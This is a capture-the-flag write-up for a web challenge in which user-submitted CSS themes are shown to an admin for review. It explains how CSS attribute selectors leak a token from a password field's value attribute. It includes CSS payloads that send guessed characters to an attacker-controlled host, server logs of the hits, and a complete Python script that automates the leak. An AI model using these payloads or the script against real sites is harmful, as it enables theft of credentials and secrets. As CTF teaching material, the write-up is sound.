## ThemeHack

## Description
Welcome to the 1st Edition of Theme's Hackathon, where anything is possible.

## Exploitation
This challenge is a theme submission platform, basically set up like a mini hackathon where people design and submit their own CSS theme for a page. You land on the homepage, see the whole hackathon branding, sign up, and log in.

<img width="1876" height="899" alt="image" src="https://github.com/user-attachments/assets/d1f8e033-a212-4b05-ac4f-8da728e0348d" />

Once you’re logged in, the core feature of the site is submitting a stylesheet URL for your theme. You paste a link to a CSS file somewhere, and the platform gives you a preview of what it looks like, plus a button to send your theme off to an admin for review.

<img width="1837" height="869" alt="image" src="https://github.com/user-attachments/assets/dae37b0d-958d-4be1-a2b2-e2d735f04534" />

The attack is clear, CSS plus user submitted stylesheets and is being reviewed by an admin, that combination give it out as CSS injection. The classic version of this attack is leaking data off a page using attribute selectors and background-image requests, but to actually pull that off you need to know what attribute the secret is sitting in and on what element. At this point we don't know that yet, so the first move was just submitting a basic test stylesheet through the preview feature and seeing what the page actually loads.

Checking the page source on the preview view showed it was pulling in a script from `/static/preview.js`. Opening that up explained everything.

<img width="1077" height="371" alt="image" src="https://github.com/user-attachments/assets/b8b70cbe-04af-484f-bb07-8b0a88d29b01" />

```
document.addEventListener("DOMContentLoaded", function () {
    var field = document.querySelector('input[name="password"]');
    if (!field) {
        return;
    }
    fetch("/api/review-token", { credentials: "same-origin" })
        .then(function (response) {
            return response.json();
        })
        .then(function (data) {
            field.setAttribute("value", data.token || "");
        })
        .catch(function () {});
});
```

This script grabs an input with `name="password"`, fetches a token from `/api/review-token`, and writes that token into the input using `setAttribute("value", data.token || "")`. That detail is the whole key to the challenge. Normally typing into a password field only updates a live DOM property, which CSS can’t see or match against. But setAttribute writes it as an actual HTML attribute sitting in the markup, and attribute selectors in CSS can absolutely match against that. So whatever this admin review flow is doing, it’s quietly dropping the real secret into something CSS injection can read.

With that confirmed, the plan became clear. Use an attribute selector to check what the value attribute on that password input starts with, and if it matches, fire off a background image request to a server I control, with the guessed character included in the request so I know exactly which letter triggered it.

First test round looked like this, checking every letter of the alphabet including special character and digits as a possible first character, passwords aren’t just lowercase letters, so the character set needs to cover uppercase, digits, and special characters too, or the script could just miss the real password entirely if it has a capital letter or a symbol in it.

```
input[name="password"][value^="a"] {
    background-image: url("http://server-i-control.com/leak?c=a");
}
input[name="password"][value^="b"] {
    background-image: url("http://server-i-control.com/leak?c=b");
}
input[name="password"][value^="c"] {
    background-image: url("http://server-i-control.com/leak?c=c");
}
input[name="password"][value^="d"] {
    background-image: url("http://server-i-control.com/leak?c=d");
}
input[name="password"][value^="e"] {
    background-image: url("http://server-i-control.com/leak?c=e");
}
input[name="password"][value^="f"] {
    background-image: url("http://server-i-control.com/leak?c=f");
}
input[name="password"][value^="g"] {
    background-image: url("http://server-i-control.com/leak?c=g");
}
input[name="password"][value^="h"] {
    background-image: url("http://server-i-control.com/leak?c=h");
}
----SNIP----
```

I started a cloudflared tunnel and python http server to host my css stylesheets on which contain the test payload.

<img width="1903" height="909" alt="image" src="https://github.com/user-attachments/assets/4eb5cac4-4e8f-4834-8660-a4b43162394a" />

```
└─$ python3 -m http.server 8000
Serving HTTP on 0.0.0.0 port 8000 (http://0.0.0.0:8000/) ...
127.0.0.1 - - [13/Oct/2026 17:08:02] "GET /theme.css HTTP/1.1" 200 -
127.0.0.1 - - [13/Oct/2026 17:08:02] code 404, message File not found
127.0.0.1 - - [13/Oct/2026 17:08:02] "GET /leak?c=f HTTP/1.1" 404 -
```

The hit came back with letter `f`, so the password starts with `f`.

From there the logic is you don’t start over, you build on top of what’s confirmed. So the next round only tests the second character, using `f` as a fixed prefix.

```
input[name="password"][value^="fa"] {
    background-image: url("http://server-i-control.com/leak?c=fa");
}
input[name="password"][value^="fb"] {
    background-image: url("http://server-i-control.com/leak?c=fb");
}
input[name="password"][value^="fc"] {
    background-image: url("http://server-i-control.com/leak?c=fc");
}
input[name="password"][value^="fd"] {
    background-image: url("http://server-i-control.com/leak?c=fd");
}
input[name="password"][value^="fe"] {
    background-image: url("http://server-i-control.com/leak?c=fe");
}
input[name="password"][value^="ff"] {
    background-image: url("http://server-i-control.com/leak?c=ff");
}
input[name="password"][value^="fg"] {
    background-image: url("http://server-i-control.com/leak?c=fg");
}
input[name="password"][value^="fh"] {
    background-image: url("http://server-i-control.com/leak?c=fh");
}
----SNIP----
```

<img width="1270" height="308" alt="image" src="https://github.com/user-attachments/assets/e1bfec6a-1de8-4ec3-9416-9641016508fc" />

All the way from letters to special character,digits and capital letter. That round came back with a hit on `l`, meaning the password starts with `fl`. Same idea again for the third character, now testing `fla`, `flb`, `flc`, and so on.

Doing this manually is painful, so to make everything easier is to automate all process.

**Solve Script**

```
import requests
import string
import time
import re
import threading
from flask import Flask, request

TARGET = "<target-url>"
CATCHER = "<my-server>"

session = requests.Session()
session.post(f"{TARGET}/login", data={"username": "user", "password": "pass"})

hits = []
current_css = ""

app = Flask(__name__)

@app.route("/solve.css")
def serve_css():
    return current_css, 200, {"Content-Type": "text/css"}

@app.route("/leak")
def leak():
    c = request.args.get("c")
    if c:
        hits.append(c)
    return "ok"

def run_flask():
    app.run(host="0.0.0.0", port=8000)

threading.Thread(target=run_flask, daemon=True).start()
time.sleep(1)

charset = string.ascii_letters + string.digits + "!@#$%^&*()-_=+[]{}<>?/.,~`'\";:|\\ "

prefix = ""
password = ""

while True:
    hits.clear()
    rules = ""
    for c in charset:
        guess = prefix + c
        safe = guess.replace('"', '\\"')
        rules += 'input[name="password"][value^="' + safe + '"] { background-image: url("' + CATCHER + '/leak?c=' + c + '"); }\n'
    current_css = rules

    r = session.post(f"{TARGET}/submit", data={"name": "round", "url": f"{CATCHER}/solve.css"})
    match = re.search(r'data-theme-id="([a-f0-9]+)"', r.text)
    if not match:
        print("could not find theme_id, dumping response")
        print(r.text)
        break
    theme_id = match.group(1)

    session.post(f"{TARGET}/report", json={"theme_id": theme_id})

    time.sleep(4)

    session.post(f"{TARGET}/delete/{theme_id}")

    if not hits:
        print("no more hits, password is:", password)
        break

    found = hits[0]
    password += found
    prefix += found
    print("so far:", password)
```
<img width="1391" height="638" alt="image" src="https://github.com/user-attachments/assets/0e32d632-1a51-477a-8d71-5d96d44325a3" />
